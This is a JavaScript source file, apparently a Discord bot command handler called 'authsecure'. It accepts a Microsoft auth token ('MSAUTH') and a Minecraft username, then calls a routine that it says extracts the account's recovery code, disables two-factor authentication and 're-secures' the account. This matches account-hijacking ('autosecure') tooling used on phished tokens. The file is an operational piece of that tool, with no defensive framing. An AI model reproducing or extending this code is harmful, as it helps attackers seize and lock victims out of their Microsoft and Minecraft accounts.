const generateuid = require('../../utils/generateuid');
const mcregex = require('../../utils/utils/mcregex');
const { queryParams } = require('../../../db/database');
const { loadUserSecureSettings, sendSecureStatusNotice, secureViaExtractedRecovery } = require('../../utils/secure/otpRecoveryFlow');

module.exports = {
    name: "authsecure",
    userOnly: true,
    callback: async (client, interaction) => {
        const dbExec = client.queryParams || queryParams;
        const msauth = interaction.fields.getTextInputValue('msauth');
        const mcign = interaction.components[1]?.components[0]?.value ? interaction.components[1].components[0].value.trim() : null;

        if (mcign && !mcregex(mcign)) {
            return interaction.reply({
                content: "Please enter a valid minecraft username!",
                ephemeral: true
            });
        }
        if (!msauth || msauth.length < 1) {
            return interaction.reply({ content: `Invalid MSAUTH`, ephemeral: true });
        }

        const settings = await loadUserSecureSettings(dbExec, interaction.user.id);

        await interaction.deferReply({ ephemeral: true });

        const uid = await generateuid();
        await sendSecureStatusNotice(
            interaction,
            uid,
            'Logged in — extracting recovery code, disabling 2FA & re-securing...',
            `UID: \`${uid}\``
        );

        try {
            await secureViaExtractedRecovery({
                client,
                interaction,
                host: msauth,
                email: null,
                mcign,
                settings,
                uid
            });
        } catch (error) {
            console.error("[AUTH_SECURE] Error:", error);
            await interaction.editReply({
                embeds: [{
                    title: `Error Securing Account`,
                    description: `An error occurred while securing your account.`,
                    color: 0xff0000
                }]
            }).catch(() => {});
        }
    }
};
